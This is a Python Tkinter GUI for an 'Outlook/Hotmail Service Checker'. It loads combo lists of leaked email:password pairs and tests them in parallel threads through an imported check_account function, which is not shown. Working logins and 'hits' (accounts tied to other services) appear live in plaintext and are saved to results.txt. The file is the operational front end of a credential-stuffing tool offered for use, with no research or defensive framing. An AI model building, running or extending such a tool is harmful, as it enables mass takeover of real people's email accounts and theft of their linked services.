import tkinter as tk
from tkinter import filedialog, ttk, messagebox
import threading
import concurrent.futures
import queue
import time
import os
from checker_core import check_account, REVERSE_SERVICE_MAPPING
from app_logging import LogManager

class OutlookCheckerGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("Outlook/Hotmail Service Checker")
        self.root.geometry("1000x800")

        # Variables
        self.filepath = tk.StringVar()
        self.total_accounts = 0
        self.processed_count = 0
        self.valid_count = 0
        self.invalid_count = 0
        self.hit_count = 0
        self.is_running = False
        self.executor = None
        self.futures = []
        self.queue = queue.Queue()
        self.results_file = "results.txt"
        self.verbose_logging = tk.BooleanVar(value=True)

        # UI Components
        self.create_widgets()
        
        # Log Manager
        self.log_manager = LogManager(self.log_text)
        
        # Update loop
        self.root.after(100, self.process_queue)
        
        # Bind window close event
        self.root.protocol("WM_DELETE_WINDOW", self.on_closing)

    def create_widgets(self):
        # File Selection Frame
        file_frame = ttk.LabelFrame(self.root, text="Configuration")
        file_frame.pack(fill="x", padx=10, pady=5)

        ttk.Label(file_frame, text="Combo List:").pack(side="left", padx=5)
        ttk.Entry(file_frame, textvariable=self.filepath, width=50).pack(side="left", padx=5)
        ttk.Button(file_frame, text="Browse", command=self.load_file).pack(side="left", padx=5)

        ttk.Label(file_frame, text="Threads:").pack(side="left", padx=5)
        self.thread_entry = ttk.Entry(file_frame, width=5)
        self.thread_entry.insert(0, "10")
        self.thread_entry.pack(side="left", padx=5)
        
        ttk.Checkbutton(file_frame, text="Verbose Logging", variable=self.verbose_logging).pack(side="left", padx=15)

        # Control Frame
        control_frame = ttk.Frame(self.root)
        control_frame.pack(fill="x", padx=10, pady=5)

        self.start_btn = ttk.Button(control_frame, text="Start Checking", command=self.start_checking)
        self.start_btn.pack(side="left", padx=5)

        self.stop_btn = ttk.Button(control_frame, text="Stop", command=self.stop_checking, state="disabled")
        self.stop_btn.pack(side="left", padx=5)
        
        ttk.Button(control_frame, text="Copy Logs", command=self.copy_logs).pack(side="right", padx=5)

        # Stats Frame
        stats_frame = ttk.LabelFrame(self.root, text="Statistics")
        stats_frame.pack(fill="x", padx=10, pady=5)

        self.stats_label = ttk.Label(stats_frame, text="Total: 0 | Processed: 0 | Valid: 0 | Invalid: 0 | Hits: 0")
        self.stats_label.pack(padx=10, pady=10)

        # Progress Bar
        self.progress = ttk.Progressbar(self.root, orient="horizontal", mode="determinate")
        self.progress.pack(fill="x", padx=10, pady=5)

        # Notebook for Hits and Logs
        self.notebook = ttk.Notebook(self.root)
        self.notebook.pack(fill="both", expand=True, padx=10, pady=5)

        # Hits Tab
        self.hits_frame = ttk.Frame(self.notebook)
        self.notebook.add(self.hits_frame, text="Live Hits")
        
        self.result_text = tk.Text(self.hits_frame, height=15, state='disabled')
        self.result_text.pack(fill="both", expand=True, padx=5, pady=5)
        # Prevent manual typing even if state is accidentally toggled
        self.result_text.bind("<Key>", lambda e: "break")
        
        hits_scrollbar = ttk.Scrollbar(self.hits_frame, command=self.result_text.yview)
        hits_scrollbar.pack(side="right", fill="y")
        self.result_text.config(yscrollcommand=hits_scrollbar.set)
        
        # Logs Tab
        self.logs_frame = ttk.Frame(self.notebook)
        self.notebook.add(self.logs_frame, text="Live Logs")
        
        self.log_text = tk.Text(self.logs_frame, height=15, state='disabled')
        self.log_text.pack(fill="both", expand=True, padx=5, pady=5)
        # Prevent manual typing even if state is accidentally toggled
        self.log_text.bind("<Key>", lambda e: "break")
        
        logs_scrollbar = ttk.Scrollbar(self.logs_frame, command=self.log_text.yview)
        logs_scrollbar.pack(side="right", fill="y")
        self.log_text.config(yscrollcommand=logs_scrollbar.set)

    def load_file(self):
        filename = filedialog.askopenfilename(filetypes=[("Text Files", "*.txt"), ("All Files", "*.*")])
        if filename:
            self.filepath.set(filename)
            self.count_accounts(filename)

    def count_accounts(self, filename):
        try:
            with open(filename, "r", encoding="utf-8", errors="ignore") as f:
                lines = [l.strip() for l in f if ":" in l]
                self.total_accounts = len(lines)
                self.update_stats()
        except Exception as e:
            messagebox.showerror("Error", f"Failed to read file: {e}")

    def update_stats(self):
        stats = f"Total: {self.total_accounts} | Processed: {self.processed_count} | Valid: {self.valid_count} | Invalid: {self.invalid_count} | Hits: {self.hit_count}"
        self.stats_label.config(text=stats)
        if self.total_accounts > 0:
            self.progress["value"] = (self.processed_count / self.total_accounts) * 100
            
    def copy_logs(self):
        self.root.clipboard_clear()
        self.root.clipboard_append(self.log_text.get("1.0", tk.END))
        messagebox.showinfo("Copied", "Logs copied to clipboard!")

    def start_checking(self):
        if not self.filepath.get():
            messagebox.showwarning("Warning", "Please select a combo list first.")
            return

        try:
            thread_count = int(self.thread_entry.get())
        except ValueError:
            messagebox.showwarning("Warning", "Invalid thread count.")
            return

        self.is_running = True
        self.start_btn.config(state="disabled")
        self.stop_btn.config(state="normal")
        
        # Reset counters
        self.processed_count = 0
        self.valid_count = 0
        self.invalid_count = 0
        self.hit_count = 0
        
        # Clear hits (handle read-only state)
        self.result_text.config(state='normal')
        self.result_text.delete(1.0, tk.END)
        self.result_text.config(state='disabled')
        
        # Clear logs (handle read-only state)
        self.log_text.config(state='normal')
        self.log_text.delete(1.0, tk.END)
        self.log_text.config(state='disabled')
        
        self.update_stats()
        
        # Log start
        self.queue.put(('LOG', {
            "timestamp": time.strftime("%H:%M:%S"), 
            "message": "--- Checking Started ---", 
            "details": {"Threads": thread_count, "Accounts": self.total_accounts}
        }))

        # Load accounts
        with open(self.filepath.get(), "r", encoding="utf-8", errors="ignore") as f:
            self.accounts = [l.strip() for l in f if ":" in l]

        # Start processing thread
        threading.Thread(target=self.run_checker, args=(thread_count,), daemon=True).start()

    def stop_checking(self):
        self.is_running = False
        self.cleanup_workers()
        self.start_btn.config(state="normal")
        self.stop_btn.config(state="disabled")
    
    def cleanup_workers(self):
        """Cleanup executor and cancel pending futures"""
        if self.executor:
            # Cancel all pending futures
            for future, _, _ in self.futures:
                if not future.done():
                    future.cancel()
            
            # Shutdown executor without waiting
            self.executor.shutdown(wait=False)
            self.executor = None
        self.futures = []
    
    def on_closing(self):
        """Handle window close event"""
        if self.is_running:
            self.is_running = False
            self.cleanup_workers()
        self.root.destroy()

    def run_checker(self, thread_count):
        def worker_log_callback(log_data):
            self.queue.put(('LOG', log_data))

        self.executor = concurrent.futures.ThreadPoolExecutor(max_workers=thread_count)
        self.futures = []
        
        for account in self.accounts:
            if not self.is_running:
                break
            
            if ":" in account:
                email, password = account.split(":", 1)
                
                future = self.executor.submit(check_account, email, password, None, None, worker_log_callback)
                self.futures.append((future, email, password))

        for future, email, password in self.futures:
            if not self.is_running:
                break
            try:
                result = future.result()
                self.queue.put(('RESULT', result, email, password))
            except Exception as e:
                self.queue.put(('RESULT', {"status": "error", "reason": str(e)}, email, password))

        self.cleanup_workers()
        self.queue.put("DONE")

    def process_queue(self):
        try:
            while True:
                try:
                    item = self.queue.get_nowait()
                except queue.Empty:
                    break

                if item == "DONE":
                    self.stop_checking()
                    self.log_manager.append_log({
                        "timestamp": time.strftime("%H:%M:%S"),
                        "message": "--- Checking Complete ---",
                        "details": {"Total": self.processed_count, "Hits": self.hit_count}
                    })
                    messagebox.showinfo("Complete", "Checking finished.")
                    continue # Keep processing in case there are more logs
                
                type_ = item[0]
                
                if type_ == 'LOG':
                    log_data = item[1]
                    if self.verbose_logging.get():
                        try:
                            self.log_manager.append_log(log_data)
                        except Exception as e:
                            print(f"Logging error: {e}")
                
                elif type_ == 'RESULT':
                    _, result, email, password = item
                    self.processed_count += 1
                    
                    if result.get("status") == "success":
                        self.valid_count += 1
                        matches = result.get("matches", [])
                        
                        services = [REVERSE_SERVICE_MAPPING.get(m, m) for m in matches]
                        if matches:
                            self.hit_count += 1
                            hit_str = f"[HIT] {email}:{password} | Services: {', '.join(services)}\n"
                        else:
                            hit_str = f"[VALID] {email}:{password} | (No matches found)\n"
                            
                        try:
                            self.result_text.config(state='normal')
                            self.result_text.insert(tk.END, hit_str)
                            self.result_text.see(tk.END)
                            self.result_text.config(state='disabled')
                            if matches:
                                self.save_hit(hit_str)
                        except Exception as e:
                            print(f"Result display error: {e}")
                    else:
                        self.invalid_count += 1
                    
                    self.update_stats()
                
                self.queue.task_done()
        except Exception as e:
            print(f"Critical error in process_queue: {e}")
        
        # Always reschedule to ensure the loop never dies
        self.root.after(100, self.process_queue)

    def save_hit(self, hit_str):
        with open(self.results_file, "a", encoding="utf-8") as f:
            f.write(hit_str)

if __name__ == "__main__":
    root = tk.Tk()
    app = OutlookCheckerGUI(root)
    root.mainloop()
